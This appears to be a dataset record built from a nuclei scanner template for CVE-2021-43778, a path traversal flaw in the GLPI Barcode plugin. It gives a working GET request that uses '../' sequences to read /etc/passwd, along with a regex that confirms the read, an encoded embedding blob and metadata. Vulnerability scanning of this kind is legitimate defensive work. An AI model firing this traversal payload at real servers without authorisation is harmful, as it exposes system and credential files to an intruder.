# Slot: cbcab101ee886a5e
## Domain
security/nuclei/high

## Invariant
GLPI plugin Barcode < 2.6.1 - Path Traversal Vulnerability.

## Context
tags: cve, cve2021, glpi, lfi, plugin, traversal, glpi-project, vkev, vuln
cwe: CWE-22
provenance: nuclei-templates/http/cves/2021/CVE-2021-43778.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/glpi/plugins/barcode/front/send.php?file=../../../../../../../../etc/passwd']

## Gate
- regex part=body values=['root:.*:0:0:'] cond=or
- status part=body values=[200] cond=or

## Embedding
+d719gThCAr4+/ftEQcBAPkP+vIh/CTp+BYK+wC9+/72/f4H+P4FEg8B7/4S9PH7BPf3CQAK9/sRCfgMEP3SCwQb7/v6Avz87hEWCgn/CgIS/QDyCPn7FxcBAdkXBuoGD972f/H98Q8l///zCAEZ+RPy8P33+usX//wTAAMTARoODxUS/wD6BgECAOX7DgIF9hHk///3BAHz9e4JBRTxDP/n7SkP3QIF9P4JBf/99fTlC/IR9fnuDBT48fUCC+v26/sKAv4D/vsjDgsS2+kD4+z+9v4YAPkU/fr9DvAG/YX7+fL28QYC6PohDuf5DwQW+PAO9fL37gUGPgIT/AsoA+UXEvgRBQH+/vvYCev4AQcCFgYYIRPq//r97Qb9DvIICwL3IQMIJ/zyDArl//3/7wf+/vYJ9gUi/A/o8+AH/5YAHQPuBRni9AbvFAf+BgcY+RIADQw1BAT98gMOBuQKJ/oVDAUR8O8KFgEA9OEV/fr7AArv+wgSAfPxBRgBBffz

## Metadata
- source: marked
- severity: high
